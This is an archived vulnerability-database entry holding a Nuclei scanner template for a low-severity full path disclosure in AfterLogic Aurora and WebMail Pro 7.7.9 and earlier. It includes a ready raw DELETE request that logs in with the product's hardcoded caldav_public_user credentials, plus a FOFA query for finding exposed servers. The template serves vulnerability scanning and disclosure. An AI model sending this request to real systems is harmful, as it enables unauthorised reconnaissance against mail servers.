---
title: 'afterlogic-path-disclosure: AfterLogic Aurora and WebMail Pro < 7.7.9 - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: afterlogic
product: AfterLogic Aurora and WebMail Pro
published: '2026-08-18'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/afterlogic-path-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/P6nxgQA52c5Nq0Ro_jc5HEXFKG1_u8ZQXB7U0obv6f87HCp3DIJIA0Z0w2pYnWxZzWowRwc99WwbOnniV0FCpDrfMALGtZmwBbRqNi5tE_XohBT8tfrXFgVnL12XSAl0RbYK-FHJlQ
references: []
---

# afterlogic-path-disclosure: AfterLogic Aurora and WebMail Pro < 7.7.9 - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/P6nxgQA52c5Nq0Ro_jc5HEXFKG1_u8ZQXB7U0obv6f87HCp3DIJIA0Z0w2pYnWxZzWowRwc99WwbOnniV0FCpDrfMALGtZmwBbRqNi5tE_XohBT8tfrXFgVnL12XSAl0RbYK-FHJlQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：AfterLogic Aurora and WebMail Pro
- **收录日期**：2026-08-18
- **PoC 状态**：Public

## 描述

AfterLogic Aurora and WebMail Pro products with 7.7.9 and all lower versions are affected by this vulnerability, simply sending an HTTP DELETE request to WebDAV EndPoint with built-in “caldav_public_user@localhost” and it’s the predefined password “caldav_public_user” allows the attacker to obtain web root path.

## PoC

```yaml
id: afterlogic-path-disclosure

info:
  name: AfterLogic Aurora and WebMail Pro < 7.7.9 - Full Path Disclosure
  author: johnk3r
  severity: low
  description: |
    AfterLogic Aurora and WebMail Pro products with 7.7.9 and all lower versions are affected by this vulnerability, simply sending an HTTP DELETE request to WebDAV EndPoint with built-in “caldav_public_user@localhost” and it’s the predefined password “caldav_public_user” allows the attacker to obtain web root path.
  impact: |
    Attackers using hardcoded credentials can obtain the web root path, potentially aiding in further attacks.
  remediation: |
    Upgrade to AfterLogic Aurora or WebMail Pro version 7.7.10 or later.
  reference:
    - https://github.com/E3SEC/AfterLogic/blob/main/CVE-2021-26292-full-path-disclosure-vulnerability.md
    - https://nvd.nist.gov/vuln/detail/CVE-2021-26292
  metadata:
    verified: true
    max-request: 1
    vendor: AfterLogic
    product: AfterLogic Aurora & WebMail
    fofa-query:
      - "X-Server: AfterlogicDAVServer"
      - "x-server: afterlogicdavserver"
  tags: afterlogic,path,disclosure,AfterLogic,vuln

http:
  - raw:
      - |
        DELETE /dav/server.php/files/personal/GIVE_ME_ERROR_TO_GET_DOC_ROOT_2021 HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic Y2FsZGF2X3B1YmxpY191c2VyQGxvY2FsaG9zdDpjYWxkYXZfcHVibGljX3VzZXI

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "caldav_public_user"
          - "GIVE_ME_ERROR_TO_GET_DOC_ROOT_2021"
        condition: and

      - type: word
        part: header
        words:
          - "application/xml"

      - type: status
        status:
          - 404
# digest: 490a00463044022079926f938dfc6e0805133a0c0b364ed55a725b069907ce77d644e35c7256cb0a02206699206a5cacefdfb8a142c64da562168482427f5d5b59673b20cbf9b6e70b6b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_afterlogic-path-disclosure-afterlogic-aurora-and-webmail-pro-7-7-9-full-path-disclosure.yaml`](../../pocs/2026/2026_afterlogic-path-disclosure-afterlogic-aurora-and-webmail-pro-7-7-9-full-path-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/afterlogic-path-disclosure.yaml
- 无
